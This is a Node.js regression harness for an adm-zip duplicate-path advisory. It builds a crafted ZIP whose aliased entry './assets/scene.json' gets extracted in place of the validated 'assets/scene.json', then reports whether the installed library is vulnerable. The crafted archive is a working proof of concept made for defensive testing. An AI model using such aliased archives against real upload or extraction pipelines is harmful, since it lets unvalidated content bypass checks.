#!/usr/bin/env node
'use strict';
/*
 * Offline adversarial regression harness for GHSA-mv5w-h6hm-qcp7 / CVE-2026-116137.
 * No npm install, network, lifecycle script, or package download is performed.
 * Supply an already integrity-verified adm-zip package directory with --package-dir
 * to execute the package-level validation/extraction mismatch test.
 */
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const assert = require('node:assert/strict');

function crc32(buf) {
  let crc = 0xffffffff;
  for (const byte of buf) {
    crc ^= byte;
    for (let i = 0; i < 8; i++) crc = (crc >>> 1) ^ (0xedb88320 & -(crc & 1));
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function makeZip(entries) {
  const locals = [];
  const centrals = [];
  let offset = 0;
  for (const entry of entries) {
    const name = Buffer.from(entry.name, 'utf8');
    const data = Buffer.from(entry.data, 'utf8');
    const crc = crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(0, 8);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    local.writeUInt16LE(0, 28);
    locals.push(local, name, data);

    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(0x0314, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0, 8);
    central.writeUInt16LE(0, 10);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt16LE(0, 30);
    central.writeUInt16LE(0, 32);
    central.writeUInt16LE(0, 34);
    central.writeUInt16LE(0, 36);
    central.writeUInt32LE(0, 38);
    central.writeUInt32LE(offset, 42);
    centrals.push(central, name);
    offset += local.length + name.length + data.length;
  }
  const centralBytes = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(centralBytes.length, 12);
  end.writeUInt32LE(offset, 16);
  end.writeUInt16LE(0, 20);
  return Buffer.concat([...locals, centralBytes, end]);
}

function centralNames(zip) {
  let eocd = -1;
  for (let i = zip.length - 22; i >= Math.max(0, zip.length - 65557); i--) {
    if (zip.readUInt32LE(i) === 0x06054b50) { eocd = i; break; }
  }
  assert.notEqual(eocd, -1, 'EOCD not found');
  const count = zip.readUInt16LE(eocd + 10);
  let cursor = zip.readUInt32LE(eocd + 16);
  const names = [];
  for (let i = 0; i < count; i++) {
    assert.equal(zip.readUInt32LE(cursor), 0x02014b50, 'invalid central header');
    const nameLen = zip.readUInt16LE(cursor + 28);
    const extraLen = zip.readUInt16LE(cursor + 30);
    const commentLen = zip.readUInt16LE(cursor + 32);
    names.push(zip.subarray(cursor + 46, cursor + 46 + nameLen).toString('utf8'));
    cursor += 46 + nameLen + extraLen + commentLen;
  }
  return names;
}

function fixture() {
  // Match CVE-2026-116137's documented alias pair exactly. Put the alias
  // first: with extractAllTo()'s default overwrite=false, it claims the
  // canonical target. getEntry('assets/scene.json') normalizes its lookup and
  // returns the later exact-name entry, so validation and extraction diverge.
  return makeZip([
    { name: './assets/scene.json', data: '{"source":"first-alias-entry"}' },
    { name: 'assets/scene.json', data: '{"source":"validated-entry"}' },
  ]);
}

function selfTestFixture() {
  const zip = fixture();
  const names = centralNames(zip);
  assert.deepEqual(names, ['./assets/scene.json', 'assets/scene.json']);
  assert.notEqual(names[0], names[1], 'the raw ZIP entry names must differ');
  assert.equal(path.posix.normalize(names[0]), names[1],
               'the advisory alias must normalize to the validated entry name');
  assert.equal(path.resolve('/tmp/admzip-fixture', ...names[0].split('/')),
               path.resolve('/tmp/admzip-fixture', ...names[1].split('/')),
               'the two distinct ZIP names must resolve to the same filesystem path');
  return { result: 'PASS', archive_bytes: zip.length, central_names: names,
    canonical_target_collision: true, package_execution: false,
    advisory_fixture: 'GHSA-mv5w-h6hm-qcp7 / CVE-2026-116137' };
}

function runAgainstPackage(packageDir) {
  const root = path.resolve(packageDir);
  const rootStat = fs.lstatSync(root);
  assert.ok(rootStat.isDirectory() && !rootStat.isSymbolicLink(),
            'package directory must be a real directory, not a symlink');
  const manifestPath = path.join(root, 'package.json');
  const manifestStat = fs.lstatSync(manifestPath);
  assert.ok(manifestStat.isFile() && !manifestStat.isSymbolicLink(),
            'package.json must be a regular file, not a symlink');
  const manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
  assert.equal(manifest.name, 'adm-zip');
  assert.equal(manifest.version, '0.6.1', 'only the exact locked package version is accepted');
  const mainPath = path.resolve(root, manifest.main || 'adm-zip.js');
  assert.ok(mainPath.startsWith(root + path.sep), 'package main must remain inside the package directory');
  const mainStat = fs.lstatSync(mainPath);
  assert.ok(mainStat.isFile() && !mainStat.isSymbolicLink(), 'package main must be a regular file');
  const AdmZip = require(mainPath);
  const archive = fixture();
  let zip;
  try { zip = new AdmZip(archive); }
  catch (error) {
    return { result: 'REJECTED_DURING_PARSE', error: String(error.message || error) };
  }
  const validated = zip.getEntry('assets/scene.json');
  assert.ok(validated, 'validation lookup entry missing');
  const validatedBytes = validated.getData().toString('utf8');
  assert.equal(validatedBytes, '{"source":"validated-entry"}');
  const aliasBytes = '{"source":"first-alias-entry"}';

  const temp = fs.mkdtempSync(path.join(os.tmpdir(), 'adm-zip-canonical-duplicate-'));
  try {
    zip.extractAllTo(temp); // exercise the library's default overwrite=false behavior
    const extracted = fs.readFileSync(path.join(temp, 'assets', 'scene.json'), 'utf8');
    const mismatch = extracted !== validatedBytes;
    return {
      result: mismatch ? 'VULNERABLE_VALIDATION_EXTRACTION_MISMATCH' : 'NO_MISMATCH_OBSERVED',
      package: manifest.name + '@' + manifest.version,
      validated_entry: validatedBytes,
      alias_entry: aliasBytes,
      extracted_file: extracted,
      validation_extraction_mismatch: mismatch,
    };
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

function main() {
  const args = process.argv.slice(2);
  if (args.includes('--self-test-fixture')) {
    process.stdout.write(JSON.stringify(selfTestFixture(), null, 2) + '\n');
    return;
  }
  const index = args.indexOf('--package-dir');
  if (index < 0 || !args[index + 1]) {
    process.stderr.write('Usage: node verify_adm_zip_duplicate_paths.js --self-test-fixture | --package-dir <verified-adm-zip-0.6.1-dir>\n');
    process.exitCode = 2;
    return;
  }
  const result = runAgainstPackage(path.resolve(args[index + 1]));
  process.stdout.write(JSON.stringify(result, null, 2) + '\n');
  if (result.result === 'VULNERABLE_VALIDATION_EXTRACTION_MISMATCH') process.exitCode = 1;
}

main();
